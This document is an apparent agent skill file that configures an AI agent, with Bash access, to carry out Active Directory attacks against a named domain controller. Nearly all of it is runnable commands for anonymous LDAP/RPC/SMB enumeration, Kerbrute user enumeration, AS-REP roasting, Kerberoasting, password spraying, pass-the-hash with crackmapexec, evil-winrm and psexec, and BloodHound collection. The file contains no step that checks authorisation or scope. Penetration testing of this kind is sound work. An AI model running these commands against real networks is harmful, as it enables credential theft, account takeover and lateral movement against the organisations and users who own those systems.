---
name: bb-ad
description: |
  Active Directory enumeration and attack techniques.
  Performs domain enumeration, user discovery, Kerberoasting, AS-REP roasting, and more.
argument-hint: "<target-dc> [--domain <domain>] [--user <user>] [--pass <pass>]"
allowed-tools:
  - Bash
  - Read
  - Write
  - Glob
  - Grep
  - TodoWrite
---

# Active Directory Enumeration & Attacks

## Overview
Comprehensive Active Directory security assessment including domain enumeration, user discovery, and common AD attack techniques.

## Phase 1: Domain Enumeration

### LDAP Anonymous Bind
```bash
ldapsearch -x -H ldap://<TARGET> -s base namingcontexts
ldapsearch -x -H ldap://<TARGET> -b "DC=domain,DC=local" "(objectClass=*)"
```

### RPC Enumeration
```bash
rpcclient -U '' -N <TARGET>
# enumdomusers
# enumdomgroups
# querydispinfo
```

### SMB Enumeration
```bash
crackmapexec smb <TARGET>
crackmapexec smb <TARGET> --shares -u '' -p ''
enum4linux -a <TARGET>
```

## Phase 2: User Enumeration

### Kerbrute
```bash
kerbrute userenum -d <DOMAIN> --dc <TARGET> /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```

### LDAP User Dump
```bash
ldapsearch -x -H ldap://<TARGET> -b "DC=domain,DC=local" "(objectClass=user)" sAMAccountName description memberOf
```

## Phase 3: Kerberos Attacks

### AS-REP Roasting
```bash
GetNPUsers.py <DOMAIN>/ -no-pass -usersfile users.txt -dc-ip <TARGET> -format hashcat
```

### Kerberoasting
```bash
GetUserSPNs.py <DOMAIN>/<USER>:<PASS> -dc-ip <TARGET> -request -outputfile kerberoast.txt
```

## Phase 4: Credential Attacks

### Password Spraying
```bash
crackmapexec smb <TARGET> -u users.txt -p 'Season2024!' -d <DOMAIN>
```

### Pass-the-Hash
```bash
crackmapexec smb <TARGET> -u <USER> -H <HASH>
evil-winrm -i <TARGET> -u <USER> -H <HASH>
impacket-psexec <DOMAIN>/<USER>@<TARGET> -hashes :<HASH>
```

## Phase 5: BloodHound

### Collection
```bash
bloodhound-python -d <DOMAIN> -u <USER> -p <PASS> -dc <TARGET> -c All
```

## Output
Document all AD findings, attack paths, and compromised accounts.
